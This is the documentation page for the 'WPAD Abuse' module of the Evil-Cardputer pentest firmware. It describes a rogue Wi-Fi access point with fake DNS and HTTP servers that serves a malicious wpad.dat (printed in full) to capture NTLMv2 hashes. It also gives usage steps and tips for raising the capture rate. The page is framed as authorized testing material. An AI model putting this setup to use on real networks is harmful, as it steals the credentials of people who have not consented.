<h1>🛰️ WPAD Abuse</h1>

<hr>

<h2>🧠 Overview</h2>
<p>
The <strong>WPAD Abuse</strong> module exploits the 
<a href="https://en.wikipedia.org/wiki/Web_Proxy_Auto-Discovery_Protocol" target="_blank">Web Proxy Auto-Discovery Protocol (WPAD)</a>
to capture <strong>NTLMv2 authentication hashes</strong>.
</p>
<p>
When a device tries to auto-discover a proxy (via <code>wpad.dat</code>), the Cardputer answers with a
<em>malicious proxy configuration</em>. If the device authenticates, the hash is intercepted and stored.
</p>

<hr>

<h2>⚙️ How It Works</h2>
<div style="border:1px solid #ccc; padding:10px; background:#f9f9f9;">
  <ul>
    <li>🛜 Starts a wifi network</li>
    <li>📡 Starts a fake <strong>DNS server</strong> (port 53)</li>
    <li>🌐 Runs a <strong>HTTP server</strong> (port 80)</li>
    <li>📝 Serves <code>wpad.dat</code> (PAC file)</li>
    <li>🔐 Captures NTLMv2 hashes when clients attempt authentication</li>
  </ul>
</div>

<hr>

<h2>📁 Involved Files</h2>
<table>
  <thead>
    <tr><th>Path</th><th>Purpose</th></tr>
  </thead>
  <tbody>
    <tr>
      <td><code>(firmware)</code> <code>wpad.dat</code></td>
      <td>PAC served directly from hardcoded value</td>
    </tr>
    <tr>
      <td><code>/evil/NTLM/ntlm_hashes.txt</code></td>
      <td>Captured NTLMv2 hashes (Hashcat-style lines)</td>
    </tr>
  </tbody>
</table>

<hr>

<h2>✳️ used <code>wpad.dat</code></h2>
<pre><code>function FindProxyForURL(url, host) {
    return "PROXY 192.168.4.1:80; DIRECT";
}
</code></pre>

<hr>

<h2>🚀 How to Use</h2>
<ol>
  <li>Boot your <strong>Evil-Cardputer</strong></li>
  <li>Select <strong>WPAD Abuse</strong> from the main menu</li>
  <li>A WiFi is started waiting for client</li>
  <li>Wait for a connected clients to request <code>wpad.dat</code></li>
  <li>Captured NTLMv2 hashes are saved automatically to SD</li>
  <li>Press <kbd>BACKSPACE</kbd> to exit and return to the menu</li>
</ol>

<p><em>💡 Tip: Combine with Rogue DHCP AP to increase capture chances by sending a 252 option trough DHCP.</em></p>

<hr>

<h2>🖥️ On-Screen Feedback</h2>
<ul>
  <li>✅ NTLMv2 counter increases when new hash is captured</li>
  <li>👤 Last <em>user/domain/client</em> displayed</li>
  <li>📡 Radar-style animation while waiting</li>
  <li>🔙 Press <kbd>BACKSPACE</kbd> to stop</li>
</ul>

<hr>

<h2>🧼 Cleanup</h2>
<ul>
  <li>Use the menu <strong>Clean NTLMv2 duplicate</strong> to remove duplicates</li>
  <li>Or manually clear <code>/evil/ntlm_hashes.txt</code></li>
</ul>

<hr>

<h2>📎 Tips & Recommendations</h2>
<ul>
  <li>Works best in <strong>AP mode</strong> with DNS hijack</li>
  <li>Most effective on Windows with auto proxy enabled</li>
  <li>Some applications can trigger the NTLMv2 authentification (Teams/Outlook/TeamViewer/etc)</li>
  <li>⚠️ Some clients (e.g., Firefox) ignore WPAD by default</li>
  <li>⚠️ If the client never used NTLMv2 before, it should send a NTLMv2 without user which is uncrackable, these are filtered</li>
</ul>

<hr>

<hr>

<h2>🔒 Ethical Notice</h2>
<blockquote>
This module is strictly for <strong>authorized penetration testing</strong>,
research, and educational purposes.<br>
Unauthorized use may break the law.
</blockquote>

<hr>
<h2>📚 References</h2>
<ul>
  <li><a href="https://datatracker.ietf.org/doc/html/draft-ietf-wrec-wpad-01#section-4.4.1" target="_blank">IETF Draft – WPAD (Section 4.4.1)</a></li>
  <li><a href="https://learn.microsoft.com/en-us/openspecs/office_protocols/ms-grvhenc/b9e676e7-e787-4020-9840-7cfe7c76044a" target="_blank">Microsoft Open Specifications – MS-GRVHENC</a></li>
  <li><a href="https://learn.microsoft.com/en-us/windows/win32/wininet/proxy-autodiscovery-url" target="_blank">Microsoft – WPAD Autodiscovery</a></li>
  <li><a href="https://en.wikipedia.org/wiki/Web_Proxy_Auto-Discovery_Protocol" target="_blank">Wikipedia – WPAD</a></li>
</ul>

<hr>